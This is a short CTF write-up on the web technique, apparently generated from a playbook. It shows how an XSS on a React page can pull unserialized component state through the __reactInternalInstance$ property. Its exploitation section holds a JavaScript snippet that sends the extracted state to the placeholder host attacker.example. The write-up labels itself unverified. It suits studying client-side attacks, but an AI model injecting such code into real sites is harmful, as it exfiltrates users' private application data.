# CTF Web - Advanced Client-Side Attacks - React Component State Extraction via reactInternalInstance$ (RCTF 2018)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0929EBCD1C573A19`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/client-side-advanced.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side-advanced.md#react-component-state-extraction-via-reactinternalinstance-rctf-2018
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** CTF Skills
**Difficulty:** 

## Description

XSS on a React-rendered page cannot directly read server-side state, but every DOM node managed by React carries a property named reactInternalInstance$ that links back to the React Fiber node. From there, .return.stateNode.state (or .memoizedState in newer versions) exposes component state that was never serialized into HTML.

## Concept

Apply the documented React Component State Extraction via reactInternalInstance$ (RCTF 2018) technique when a challenge shows the same pattern.

## Objective

Apply the documented React Component State Extraction via reactInternalInstance$ (RCTF 2018) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed.

## Indicators

- XSS on a React-rendered page cannot directly read server-side state, but every DOM node managed by React carries a property named reactInternalInstance$ that links back to the Reac
- React Component State Extraction via reactInternalInstance$ (RCTF 2018)

## Phases

### analysis: Recognize React Component State Extraction via reactInternalInstance$ (RCTF 2018)

XSS on a React-rendered page cannot directly read server-side state, but every DOM node managed by React carries a property named reactInternalInstance$ that links back to the React Fiber node. From there, .return.stateNode.state (or .memoizedState in newer versions) exposes component state that was never serialized into HTML.

### exploitation: React Component State Extraction via reactInternalInstance$ (RCTF 2018)

Apply the documented react component state extraction via reactinternalinstance$ (rctf 2018) technique with challenge-specific parameters and inspect the result.

```javascript
const key = Object.keys(document.querySelector('[data-react-root]'))
  .find(k => k.startsWith('__reactInternalInstance$'));
const fiber = document.querySelector('[data-react-root]')[key];
const state = fiber.return.stateNode.state;
fetch('https://attacker.example/log?s=' + encodeURIComponent(JSON.stringify(state)));
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/client-side-advanced.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side-advanced.md#react-component-state-extraction-via-reactinternalinstance-rctf-2018

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
